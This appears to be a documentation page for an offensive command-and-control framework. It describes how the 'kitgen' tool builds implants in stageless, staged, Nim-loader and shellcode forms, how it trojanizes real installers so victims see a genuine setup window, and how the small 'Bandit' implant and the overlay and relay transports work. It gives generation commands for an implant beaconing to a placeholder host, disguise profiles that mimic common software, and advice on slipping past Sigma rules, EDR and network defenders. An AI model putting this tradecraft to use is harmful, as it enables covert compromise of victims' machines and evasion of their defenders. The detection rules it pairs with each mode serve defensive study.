# Deployment Modes

`kitgen generate --mode <stageless|staged|nim-loader|shellcode>` emits different delivery artifacts that all converge on the **same** fully-functional rascal joining the mesh. Only the delivery differs.

*Figure — four artifacts, one convergence point. Status per mode is in the table below.*

```mermaid
graph TD
    gen["kitgen generate --mode <x>"]
    gen --> stageless["1 · Stageless\nfull rascal binary (~33 MB)"]
    gen --> staged["2 · Staged\nGo stub + payload.enc +\nstaging-key.enc (~12 MB stub)"]
    gen --> nim["Nim-loader\nnative rd_loader.exe\n(RC4-masked, disguised)"]
    gen --> shellcode["3 · Shellcode\nstub.bin (PIC C) +\npayload.enc (~2-4 KB)"]

    stageless --> mesh[Same rascal\njoins the mesh]
    staged -->|"fetches + decrypts\nat runtime"| mesh
    nim -->|"decodes + runs\nthe embedded rascal"| mesh
    shellcode -.->|"loader stages — rest-gap,\nsee table below"| mesh
```

| Mode | Artifact(s) | Size | On-disk footprint | Status |
|---|---|---|---|---|
| **1 · Stageless** | full `rascal` | **~33 MB** (linux/amd64, `-s -w -trimpath`) | binary (or ghosting) | ✅ Done — today's default |
| **2 · Staged** | Go `stub` + `payload.enc` + `staging-key.enc` | **~12 MB** stub | stub only (self-deletes); rascal never in cleartext on disk (Linux memfd) | ✅ Done (`cmd/stub`) |
| **· Nim-loader** | native Nim `rd_loader.exe` (payload embedded, or + disguised sidecar) | **~37 MB** embedded / **~130 KB** loader + sidecar | loader PE; recovered rascal briefly written to temp (P4) | ✅ Done — **windows/amd64 only**; build host needs `nim` + `mingw-w64` |
| **3 · Shellcode** | `stub.bin` (PIC C) + `payload.enc` | ~2–4 KB (target) | none (in-memory, intended) | ⏳ **Rest-gap** — resolver runtime-verified, loader stages TODO |

**Nim-loader** wraps a stageless rascal in a tiny native loader (no Go-runtime fingerprint of its own): the rascal is built, RC4-masked + disguise-wrapped by `pkg/loaderpack`, and cross-compiled into a Windows PE via mingw — one command. Pick the on-disk disguise with `--loader-disguise` (teams/onedrive/chrome/edge/slack/zoom/**adobe/java/sevenzip/firewall/vpn**/ipv4/json — the last five mimic common installer/updater binaries and pair naturally with wrapper mode), the RC4 key with `--loader-key`, and embed-vs-sidecar delivery with `--loader-sidecar`. Each disguise profile supplies a default dropped-image name, on-disk blob filename, and encoding; override the first two independently with `--loader-proc-name` / `--loader-data-name` (the encoding is baked, so a renamed blob still decodes), and drop the rascal outside `%TEMP%` with `--rascal-drop-dir`. RC4 here is **obfuscation, not confidentiality** — the key ships in the loader. See [`loader/nim/README.md`](../../loader/nim/README.md).

### Installer wrapper (`--installer-mode wrap`, blueprint C1)

nim-loader can also **trojanize a real installer**. With `--installer-mode wrap --installer-binary <path>` the operator's **own** installer is RC4-masked and embedded alongside the rascal; on-target the loader launches the **real installer** (visible, foreground — the legitimacy the victim expects) **and** drops + starts the rascal. The rascal is forced **embedded** (the wrapper is a single installer-looking artifact; `--loader-sidecar` is ignored), and `--installer-name` sets the dropped installer's filename (default: the binary's basename). Name the output like the installer (`--out TeamsSetup.exe`) so the artifact matches expectations.

**Configurable launch (all only meaningful in wrap mode):**

- `--installer-args "<str>"` — args passed to the installer, e.g. `"/S /quiet /norestart"` for a silent install.
- `--installer-hidden` — launch the installer with a hidden window (pair with silent args when you *don't* want the setup UI; the default is visible, which is the legitimacy the victim expects).
- `--installer-drop-dir <dir>` — drop + run the installer from a specific directory instead of the Windows temp dir (a plausible cache/programdata path is less anomalous than `%TEMP%` for some installers).
- `--installer-wait` — block until the installer exits before continuing.
- **Start order** — default is **installer first** (the expected setup window appears promptly, then the rascal starts covertly). `--rascal-first` inverts it (establish the rascal before the visible installer runs).
- `--rascal-delay <dur>` — wait a Go-duration (e.g. `3s`, `500ms`) before starting the rascal, letting the installer settle first.
- `--rascal-gate` — start the rascal **only if the installer exits 0**. This reads the installer's exit code, so it implies `--installer-wait` and forces installer-first order (incompatible with `--rascal-first`); a cancelled or failed cover install then leaves **no beacon** — a quiet exit 0.

**Scope-gated / default-deny:** the framework **never ships or downloads** a third-party installer — the operator supplies their own authorized copy via `--installer-binary` and bears authorization to redistribute/trojanize it. **Rest-gap:** the wrapper is **not code-signed** (no Authenticode) — SmartScreen/Gatekeeper still flag the unsigned binary; signing is the operator's responsibility. Blueprint follow-ups C2 (DLL side-load) and C3 (MSI transform) remain open.

## Honest size note

A Go binary **cannot** reach KB scale — the runtime + uTLS/http2/crypto stack has a hard floor in the low double-digit MB. The measured Mode-2 stub is **~12 MB**; the earlier "~50–100 KB" figure was retracted in the blueprint. The "~2–4 KB" figure applies **only** to the Mode-3 C/ASM PIC stub.

## The staged trade-off (honest)

Staged does **not** reduce total bytes (~12 MB stub + ~33 MB payload > ~33 MB stageless). The value is qualitative:

- The rascal never lands in cleartext on disk (Linux memfd).
- Smaller initial-access footprint.
- The big fetch goes to a **legitimate-looking cloud API** instead of operator infra.
- The payload is encrypted + **one-time** — the key is deleted after fetch, so the residual blob is worthless.

For pure byte-thrift, use stageless. See [Staging and Crypto](Staging-and-Crypto.md) for the channel/crypto detail.

## Mode 3 (shellcode) — exactly what is verified vs TODO


| Component | Status |
|---|---|
| `peb_base` (`GS:[0x60]`) | implemented — **runtime-verified** (Win11 ARM64 x64-emu) |
| `find_module` (PEB LDR walk, ror13) | implemented — **runtime** (bases == `GetModuleHandle`) |
| `find_export` (export dir, ror13, forward-guard) | implemented — **runtime** (6 exports == `GetProcAddress`) |
| `find_config` (marker scan), `stub_entry` orchestration | implemented — **compile-only** |
| `fetch_https` (WinHTTP) | ⛔ **TODO scaffold — returns `-1`** |
| `aes256_gcm_open` | ⛔ **TODO scaffold — returns `-1`** |
| `exec_payload` (in-memory PE map) | ⛔ **TODO scaffold — returns `-1`** |
| PIC-blob injection / full loader runtime | **UNVERIFIED** |

The three loader stages deliberately `return -1` rather than fake success; `stub_entry` resolves KERNEL32 then bails at the first `fetch_https`. `build.sh` Stage 2 (flat `.bin`) **exits 3** if no `objcopy` is present rather than emit a fake artifact, and `kitgen generate --mode shellcode` **honestly aborts** with a pointer to the README. TLS honesty: the PIC stub would use OS schannel (WinHTTP) — a *different* fingerprint than the Mode-2 uTLS Chrome ClientHello.

Detection pairing: `detection/yara/mode3_pic_stub.yar` (low confidence — validated against a dev-compiled, unpatched `stub.bin`).

## Bandit — a different kind of implant, not a fourth delivery mode

Modes 1–3 all converge on **the same rascal** joining the mesh; only delivery differs. **Bandit** does not. It is a separate implant type (`bandit-src/`, `pkg/bandit`, `kitgen bandit`) whose whole point is that it is **not** a rascal: ~13 KB of position-independent code, no libp2p, no mesh. The mesh begins at its *handler*.

| | Bandit | Mode-3 stub |
|---|---|---|
| blob | **13 380 B** (windows/x64) / **13 008 B** (linux/x64) / **13 248 B** (linux/arm64) — measured | 645 B — but see below |
| entry at offset 0 | **yes**, asserted by the build | **no** — `stub_entry` was at `+0x21b` |
| `.rdata` preserved | **yes** (one merged section) | **no** — `--only-section=.text` drops it |
| taskable | **yes** — beacon loop, `exec`, modules | no — one-shot fetch-and-detonate |
| authority | **SHA-256 hash chain**: a PSK leak is not RCE | PSK-derived key only |
| crypto | ChaCha20-Poly1305 + SHA-256, hand-written, **KAT-verified** | AES-GCM — `return -1` |
| transports | HTTP **and** a local plane (named pipe / AF_UNIX) | WinHTTP — `return -1` |
| executed on a target | **yes** — windows/x64 and linux/arm64 | no |

Bandit is **not a replacement** for Mode 3's goal (land a full rascal from a tiny buffer) — that is its `BOP_STAGEUP` opcode, which currently answers *not implemented* rather than pretending. What Bandit adds today is a **taskable** beachhead: receive commands, run them, and load PIC modules — with an authority model the other non-mesh planes in this repository do not have.

### Why a mini-implant at all

A rascal is 31–38 MB. That is the right artifact once a foothold is worth keeping and the wrong one for the first thirty seconds of an intrusion, for a host you may lose, or for an RCE with a small buffer. Bandit occupies that gap.

### Authority — the hash chain

`pkg/polling`, `pkg/lots` and `pkg/teamsc2` all execute any command that decrypts under a PSK-derived key: **a PSK leak is RCE on every implant on those planes.** Bandit does not inherit it.

```
s     = 32 random bytes, operator-side only
T[0]  = s,  T[i+1] = SHA256(T[i])
baked = T[N]                          <- into the implant
task k reveals T[N-k]
```

A task is accepted only if `SHA256^j(token) == head` for `j` in `1..64`, then `head = token`. So: a **PSK/reg_key leak** lets an attacker read results and impersonate the agent *to the handler* but **not task the host**; a **captured implant** holds a spent head and forging the next token needs a preimage. Cost: ~0 bytes, where Ed25519 would have been +4–6 KB (CNG has no Ed25519 to borrow). Price: tasks are ordered, finite, single-writer, and at most **63 consecutive lost tasks** are tolerated.

### The two transport planes, and when each is wrong

`kitgen bandit transports [windows|linux]` prints this with the per-OS detail.

| plane | buys | needs | do not use if |
|---|---|---|---|
| **local** (named pipe / AF_UNIX) | **quiet** — no network egress at all; a defender sees ordinary local IPC | a handler process on the same host | nothing is listening there yet — this plane does not bootstrap itself |
| **http** | **reach** — works with nothing else deployed | a listener speaking the Bandit wire contract | the operator console is the listener (that is an inbound internet listener on your own infrastructure) |

Recommended order: ① local, handled by a rascal on the host · ② http to a handler rascal in the same network · ③ http to a redirector you control · ④ http straight to the console — **lab only**.

Both planes are compiled in; the config picks the primary and `--fallback` allows the other as a retry.

### Honest status

**The windows/x64 and linux/arm64 blobs have been run end-to-end on real hosts**: mapped RW→`PAGE_EXECUTE_READ` (never RWX) and called at offset 0 from an arbitrary address with no relocation step, ~60 beacons over WinHTTP, `exec` through `cmd.exe` with output returned, retasking, and a clean scrubbing exit. The C3 authority gate was proven in **both** negative directions — a forged token and a spent token were each dropped silently, and in both cases the next legitimate task still landed, so a failed forgery does not desynchronise the chain.

All three planes are driven: HTTP, the **AF_UNIX plane** with **zero TCP sockets** measured on the live implant process (the plane's entire claim, measured rather than asserted), and the **Windows named pipe** with the complete authority matrix — forged token dropped, next legitimate task landing, spent token dropped, next legitimate task landing. What the runs do **not** cover: **linux/x64 was never executed** (only arm64 — the syscall numbers, the trap instruction and the clone/dup3 argument order are per-architecture), delivery was a **standalone runner**, so none of `loader/sc`'s injection techniques is tested; and it is **not a Defender bypass claim** — real-time protection was on with no detection, but the host had **0 ASR rules**, no network protection and **no MDE/EDR onboarding**. The COFF/BOF loader module and the stage-up module are **not written** (`BOP_STAGEUP` answered `not implemented` during the run).

One finding worth carrying into detection work: **Sysmon recorded the run correctly and the paired Sigma rule did not fire**, because it keys on a LOLBin parent and the parent was an unknown binary in `%TEMP%`. A third rule was added for the measured case. Once Bandit is *injected* rather than run standalone the parent is a legitimate signed process and no `process_creation` rule sees it — that needs EDR or ETW-TI telemetry.

`kitgen bandit gaps` prints the full ledger. Read it before deploying.

Linux-specific, and refused at generation time rather than discovered on target: the Linux HTTP plane is **plaintext** and takes a **literal IPv4 only** (no TLS client, no DNS resolver fits the budget), and the domain-join gate cannot be answered on Linux.

### Generating

```bash
cd bandit-src && ./build.sh all          # needs zig + mingw-w64 on the build host

export MESH_PSK='…'                       # outbound key derived from it, never on argv
kitgen bandit transports
kitgen bandit generate --os windows --transport http \
    --host cdn.example.com --port 443 --path /api/v1/sync \
    --jitter 35 --gate-debugged --out bandit.bin
kitgen bandit inspect --in bandit.bin
kitgen bandit gaps
```

Output formats: `raw hex b64 c ps1 cs vba nim rs escape` — the `nim` form feeds `loader/sc/build.sh --embed`, which already carries seven injection techniques and the environmental-keying gates.

`generate` prints the **chain seed** once and writes it nowhere. Without it the implant can never be tasked; with it, anyone can.

Detection pairing: `detection/yara/bandit_pic_implant.yar` (validated HIT/MISS per target, with a third rule deleted for firing on `kitgen` itself) + `detection/sigma/bandit_implant_beacon.yml` (the behavioural half, which is the honest one — Bandit carries no fixed marker).

Source of truth: [`bandit-src/README.md`](../../bandit-src/README.md).

## Loader templates

`stub-src/templates/{macro.vba,hta.html,ps1.ps1}` are initial-access loader scaffolds for the stub.


## Ratatoskr overlay transport — provisioning order

Ratatoskr (`-transport ovl` / `ovl+tcp`) requires a reachable peering hub before
agent kits are deployed. The hub identity must exist first, because any peering a
kit is pointed at pins the hub's ed25519 public key with `?key=` — and that key
cannot be known until the hub identity exists.

**Steps, in this order:**

```
# 1. Generate the hub identity and peering URI (-o, --host, --listen; no --out)
kitgen ovl-identity -o hub-identity.key --host hub.example.com
#    prints exactly three lines: identity path, hex public key, and the last
#    line is the pinned peering URI, e.g.
#      tls://hub.example.com:443?key=<64-hex>
#    No password is taken or printed: the link password is derived from the PSK
#    inside the agent, and ?password=/userinfo in --listen are rejected.
#    --listen defaults to tls://0.0.0.0:443; a wildcard listen needs --host, and
#    a --host NAME must be publicly resolvable (the agent resolves over DoH only,
#    with no local-resolver fallback).
#    Keep hub-identity.key secret; the peering URI is the only artefact to share.

# 2. Start the hub (ratatoskr-hub = transport ovl+tcp, listener tls://0.0.0.0:443;
#    needs a kit built with -tags meshalt / --transport ovl or rly)
rascal -profile ratatoskr-hub -identity hub-identity.key -psk "$MESH_PSK"

# 3. Seal the hub/peer bootstrap address(es) into a dead drop via the controller
#    REPL (with MESH_PSK exported), then publish the blob:
#      deaddrop-encode 24h <multiaddr> [multiaddr…]
#    It prints the base64 blob plus a LoTS placement snippet. The sealed payload
#    is encrypted with keyderiv.Key32(psk, "deaddrop"), so publishing it openly
#    reveals nothing without the PSK. On an overlay-only agent the addresses must
#    be overlay multiaddrs (psk-derived mesh component); a target kit never bakes
#    one — -ovl-peer / --ovl-peer is for lab and hub-to-hub links only.

# 4. Build the agent kit. No peering and no dead-drop URL are baked:
kitgen generate --profile ratatoskr …
#    (--ratatoskr is shorthand for --transport ovl --profile ratatoskr.)
#    At launch the rascal takes its dead-drop channel as a RUNTIME flag —
#    -deaddrop-http <url>, -deaddrop-doh-txt, -deaddrop-gist, -deaddrop-lots,
#    -deaddrop-chain, -deaddrop-image or -deaddrop-static <blob>.
#    There is no kitgen --deaddrop-http flag.
```

Kits find the hub at first run through the dead-drop cascade; if the hub moves,
publish a fresh drop and any running agent re-fetches it on the next
`StartResilient` cycle.

### When this is the wrong answer

An overlay transport introduces a **long-lived peering to a host the operator
controls** — the hub. Unlike a TCP rascal that dials sibling peers across the
network, an overlay-only node holds a persistent connection to a single
attributable operator endpoint. That is a different exposure profile:

- A network defender correlating "persistent TLS connection to one external IP on
  port 443" can identify the hub without decrypting anything.
- The agent's ClientHello is Go-shaped; `-tls-mimic` is refused in overlay mode.
  The `ws://` + reverse proxy posture moves TLS off the rascal but does not
  remove the peering pattern.
- Losing the hub breaks mesh reach for `ovl`-only nodes entirely (bridge nodes
  on `ovl+tcp` retain TCP reach).

Use Ratatoskr when: the engagement needs NAT traversal without relay reservations,
the operator cannot deploy reachable bootstrap IPs for every target, or the
address-stability guarantee is operationally necessary.

Prefer classic TCP/WS with mDNS/DHT discovery when: attribution of a persistent
hub connection is a higher risk than peer enumeration, the deployment is
short-lived, or the target environment can reach operator infrastructure directly.

## Gjallarhorn relay transport — how the capability reaches a host

The relay transport (`-transport rly` / `rly+tcp`, `relayalt` build tag) is
**not a delivery mode** — it is one more way to reach the mesh, like Ratatoskr
above. But unlike every other transport it has a *provisioning* shape worth
putting beside the modes, because the transport set is fixed at `libp2p.New`:
**an agent that came up on `tcp` can never open a relay tunnel later, however
it is tasked.**

So there are exactly two routes, and the default is the second one:

1. **Baked, by name.** `kitgen generate --transport rly+tcp --profile
   gjallarhorn-hub` for the operator-side endpoint, or `--transport rly
   --profile gjallarhorn-burst` for an agent. `rly`/`rly+tcp` always add
   `-tags relayalt`. **No other preset carries this transport** — a
   `stealth`-named profile that silently enabled a technique with public
   signatures would make the whole preset ladder dishonest, and a test iterates
   every builtin to keep it that way.
2. **Delivered, as a sibling process.** `rly deliver` starts a *second* rascal —
   built `-tags relayalt --transport rly+tcp --capset sleeper` — as a direct
   child of the running implant; the two meet on the local mesh over loopback.
   This is the default route because baking the relay into every kit would put
   the relay front end's hostname and its two API paths — the strongest YARA
   material the feature produces — into the string table of artefacts that
   never use them. See [Command Reference ▸ `rly`](Command-Reference.md) for the
   three costs, none removable.

### When a relay transport is the wrong answer

A relay transport removes the attributable **operator** endpoint that Ratatoskr's
hub has: the relayed address is allocated by **Microsoft**, so there is no
operator IP for a defender to correlate a persistent connection against. That is
the one thing it genuinely buys. It is narrower than it sounds — the agent still
holds a sustained TLS session to a **named destination that is in a vendor's
detection content** — and it is bought at prices that are higher than the
overlay's for most engagements.

- **This is a published, signatured technique.** It was documented on
  **2026-06-16** by a commercial endpoint vendor as the channel of a Go backdoor
  used in a ransomware intrusion — anonymous visitor token, the conferencing
  provider's own relay for connection setup, then a QUIC session to C2. That is,
  to the packet, what this transport does. **Choosing it is choosing a technique
  that is already in a vendor's detection content.** What the alternatives'
  vendor coverage looks like is **not measured here** — nobody has checked which
  sensors carry content for Yggdrasil-overlay C2 or for `ws` + `-tls-mimic`, so
  this page will not report them as absent from it. The asymmetry it *can*
  state is narrower and still decisive: for this transport there is a dated
  publication naming the channel, and for the Yggdrasil overlay and `ws` +
  `-tls-mimic` there is not.
- **The premise is unverified here.** The whole reason to pick this destination
  is that enterprises exempt it from TLS inspection on the vendor's own advice —
  but the measurement network had **no TLS-inspecting proxy in the path**, so
  nothing here establishes that it gets through one. If the target's proxy *does*
  inspect, this is a TLS session to a host the proxy will terminate like any
  other, and you have paid the signature for nothing.
- **`-tls-mimic` is refused**, as in overlay mode. There is no fingerprint
  blending to add on top.
- **`persistent` is a continuously-held allocation.** A host maintaining a
  session to a conferencing relay while sitting in no meeting is an anomaly on
  its own, which is why `-work-hours` gates it continuously and why `burst` —
  not `persistent` — is the posture for a target host.
- **The delivered route's loudest artefact is not on the network.** It is the
  parent/child process pair: a direct child of the implant with a loopback
  `-bootstrap` and a sustained TLS session to a conferencing relay. That is
  readable from process and socket telemetry with **no inspection of the relay
  traffic at all**, and EDR telemetry reads process relationships well.
- **It cannot bootstrap a dead host.** `-rly-signal site`/`poll` make it nearly
  bootstrap-capable — a slow channel pulls up a fast one — but a host whose last
  channel is already dead cannot be resurrected by this.

**Use it when:** the engagement specifically needs egress that looks like
conferencing traffic to a destination the target is known to permit, and the
operator has accepted that the technique carries published signatures. The
honest best case is the `burst` posture on an agent paired with an
operator-controlled `gjallarhorn-hub`.

**Prefer Ratatoskr or `ws`/`--tls-mimic` when:** the target's egress inspection
is unknown (which is the common case), the engagement is long-lived enough for a
continuously-held allocation to matter, or the detection content a vendor already
ships is a higher risk than a persistent connection to an operator hub.

Full detail, with the measurements and their limits:
[Transport and Networking ▸ Gjallarhorn](Transport-and-Networking.md#gjallarhorn-relay-transport).
